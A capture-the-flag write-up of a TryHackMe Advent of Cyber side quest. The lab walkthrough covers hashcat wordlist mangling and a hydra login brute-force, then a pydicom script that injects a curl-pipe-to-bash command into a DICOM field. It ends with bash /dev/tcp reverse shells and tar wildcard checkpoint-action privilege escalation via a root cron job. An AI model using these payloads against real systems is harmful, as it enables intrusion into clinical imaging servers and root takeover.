# SQ3: Doctors Orders Write-up

![Picture of the room](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/00_Room.png)
> Link to the room: [SQ3: Doctors Orders](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp)

Another Advent of Cyber Side quest just dropped. I'm pretty busy currently, but I'll still want to get out this write-up. Im afraid this write-up wont turn out as detailed as I tend to write them

Anyway, let's focus on the Side quest. The Sheriff Hashley has tasked us to figure out what's wrong with the doctor, maybe the Yeti has something to do with the doctors sudden shift in commitment

In this room, we are going to perform OSINT to figure out who is targeting the `clinic` and retrace how the attacker did it. We will repeat that and then proceed to escalate our privileges

## OSINT

There is a website hosted on port `8080`

![Picture of CypherCreek](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/01_CypherCreek-site.png)

This page looks like an old internet forum from 2008.
I clicked around through the page and found a section that listed every existing user

![Picture of Users](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/02_Exitisting-users.png)

I checked each user and what they posted, I found the following conversation about password managers, and an interesting comment from a user called `F1r3wall_Phil`

![Picture of Conversation](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/03_Password-convo.png)

This could be an indicator on how to crack a password for one of the users on that post, as Phil himself mentioned he did during a tech demo. For now, I am asuming `RidgeRunner_84` is the one that targeted the clinic, as his whole profile looks really suspicious. 

![Picture of Conversation](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/04_RidgeRunner_84.png)

Phil told us how he got a password for a user on this site. RidgeRunner is the only one that names a favorite word - a favorite dessert. I can't share the word, so please follow these instructions

1. Make a wordlist using this word, capitalize the beginning and one without that. Also 2 further variations with the hashtag `#`
2. Now, append years from 1980-2026, since the user might've used his birthyear instead the current year or the year he signed up for Cyberspace. 
3. Mangle these words using hashcat rules, this is how we are going to make an in depth wordlist. Read more about it in the **References** tab of the write-up

Here is how we will continue from there on:

```bash
# wordlist.txt is your previously created wordlist
hashcat --force wordlist.txt -r /usr/local/hashcat/rules/best64.rule --stdout > hashcat_words.txt

# Create a rule to append exclamation marks, save as exclamations.rule
:  
$!

# Now, mangle all previous results with our custom rule
hashcat --force hashcat_words.txt -r exclamations.rule -r /usr/local/hashcat/rules/best64.rule --stdout | sort -u > mangled_words.txt
```

I tried the login form on The Town Cryer, but there was also a login on the `/peakbook` site of the page, so I tried both pages. However, `/peakbook` worked instead of the town Cryer

```bash
hydra -l RidgeRunner_84 -P mangled_words.txt TARGET -s 8080 -f \http-post-form "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password"
```
> The error message at the end was used, as that's the error that appears when a login is invalid

![Pass found](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/05_Password-found.png)
> Sadly, that took me A LOT of time, as I was running a wordlist with only 2026 and 2004. Some friendly fella gave me the hint to try potential birth years as well :)

Now once we logged in to PeakBook, a facebook rip off, and check our profile, we can see that we are logged in as a user called  `Ben Dit`. We have 3 ongoing messages, one with the Doctor. Looking at the history, we can notice that Ben Dit is kind of blackmailing the doctor

![Pass found](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/06_Blackmailing.png)

From there on, I went on a long research about whatever RadiantView is, and what AE titles even are. I wont go into detail, please again, check the **References** section of the write-up about `dicom`.

To connect to the Dicom service, which is listening on port `11112` (I checked with a full `-p 11112` port scan from nmap after my initial scan), and confirmed the service was running. Then, I installed a tool with which you can connect to that service

```bash
sudo apt-get install dcmtk
```

We connect to the service with

```bash
echoscu -v -aet HAYWRD_XR1 -aec <called AE> IP 11112
```

![AE testing](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/07_testing-AE.png)

Okay, the called AE is recognized. Now that we know we can reach the dicom service, we want to send a crafted `.dcm` package there, which will connect back to our listener. After a lot of looking around, I found this exploit

```python
from pydicom.dataset import FileDataset, FileMetaDataset
from pydicom.uid import (
    SecondaryCaptureImageStorage,
    ExplicitVRLittleEndian,
    generate_uid
)
from datetime import datetime

meta = FileMetaDataset()
meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
meta.MediaStorageSOPInstanceUID = generate_uid()
meta.TransferSyntaxUID = ExplicitVRLittleEndian
meta.ImplementationClassUID = generate_uid()

ds = FileDataset("inj.dcm", {}, file_meta=meta, preamble=b"\0" * 128)

ds.SOPClassUID = SecondaryCaptureImageStorage
ds.SOPInstanceUID = meta.MediaStorageSOPInstanceUID
ds.PatientName = "Test"
ds.PatientID = "12345"
ds.Modality = "OT"
ds.StudyInstanceUID = generate_uid()
ds.SeriesInstanceUID = generate_uid()
ds.StudyDate = datetime.now().strftime("%Y%m%d")
ds.StudyTime = datetime.now().strftime("%H%M%S")
ds.Rows = 1
ds.Columns = 1
ds.SamplesPerPixel = 1
ds.PhotometricInterpretation = "MONOCHROME2"
ds.BitsAllocated = 8
ds.BitsStored = 8
ds.HighBit = 7
ds.PixelRepresentation = 0
ds.PixelData = b"\x00"
ds.InstitutionName = "x;curl -s http://YOUR_IP:8000/c|bash;" #put your own IP here
ds.save_as("inj.dcm", write_like_original=False)
```
> Please remember to change your IP, as we will make the dicom service request a file which will connect back to us. Please also install the library `pydicom` -> `pip install pydicom`

This exploit uses a python library called `pydicom`. Dicom reads and manages Patient data in `.dcm` files. This exploit basically crafts a malicious file, with witch the server will connect back to us, trying to execute our shell payload in a shell file called `c`. In that file, we enter a reverse shell payload. You see where this is going. 

After you created the script, create the shell
```bash
cat > c <<'EOF'
#!/bin/bash
bash -c 'exec bash -i &>/dev/tcp/YOUR_IP/4444 <&1'
EOF
```

After that, host it on your own server

```bash
python3 -m http.server 8000
```

And start a listener

```bash
nc -lvnp 4444
```

Once you did all that, generate the file, using your exploit `python3 inject.py`

Now in the end, send the crafted malicious package to the dicom
```bash
storescu -v -aet HAYWRD_XR1 -aec <called AE> IP 11112 inj.dcm
```

![Reverse shell](/Medium_rooms/Doctors-Orders(AoC_2026)/Screenshots/08_rev-shell.png)

## Privilege escalation

Since I am in a hurry, I wont describe again how I usually approach privilege escalation. When I investigated the cron jobs on the machine, I found the following cronjob
```bash
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```
> At `/etc/cron.d/orthanc-backup`

Looking at what the shell does, I noticed something interesting
```bash
#\!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

It compresses every file in that directory with `tar`. The wildcard `*` character however is the real vulnerable thing. I already stumbled across that back in another CTF. I wrote that down, from a site I gotten it from, and I luckily found it again. So if you want to read more about how it works, check it out [here](https://hacktricks.wiki/en/linux-hardening/interesting-files-permissions/wildcards-spare-tricks.html) or at the **References** section of the write-up

We can't directly write in the `/var/backups` directory, but we can search for a location in `/var` where we could write

```bash
find /var -type d -writable 2> /dev/null
```
> The first thing you'll find is `/var/lib/orthanc/archive`

Now there, we will enter the following shell. 

We want to get a connection back on our listener
```bash
cat > exploit.sh <<'EOF'
#!/bin/bash
bash -c 'exec bash -i &>/dev/tcp/YOUR_IP/5555 <&1'
EOF
```

Now, in the same directory, we are going to abuse the ``--checkpoint-action`` feature. Enter the commands in order
```bash
chmod +x exploit.sh 
touch -- "--checkpoint=1" 
touch -- "--checkpoint-action=exec=sh exploit.sh"
```

Waiting for a connection might take up to five minutes, as the cron job is configured like that. As soon as you get the connection back, just change to the `/root` directory to get your final flag

## Conclusion

VERY challenging CTF, if not my most challenging so far. Im surprised it's still considered medium. We first had to figure out which user was targeting the clinic, that was an easy OSINT exercise. However, Everything after that was hard! Especially the dicom exploitation. I won't lie, I had to look up the solution for that. However, I did a lot of research regarding dicom, to the point that I understood what the vulnerability was.

As this room was very challenging, I am afraid I wont be able to do any more write-ups for the side quests. I'll still try to attempt them. If one side quest is easier, I will try to make a new write-up on it. Thanks for reading all the way to the end, I hope I was able to help you out. 
## References
- https://infinitelogins.com/2020/11/16/using-hashcat-rules-to-create-custom-wordlists/
- https://www.saravanansubramanian.com/blog/dicom-troubleshooting/
- https://www.ioactive.com/penetration-testing-of-the-dicom-protocol-real-world-attacks/
- https://hacktricks.wiki/en/linux-hardening/interesting-files-permissions/wildcards-spare-tricks.html
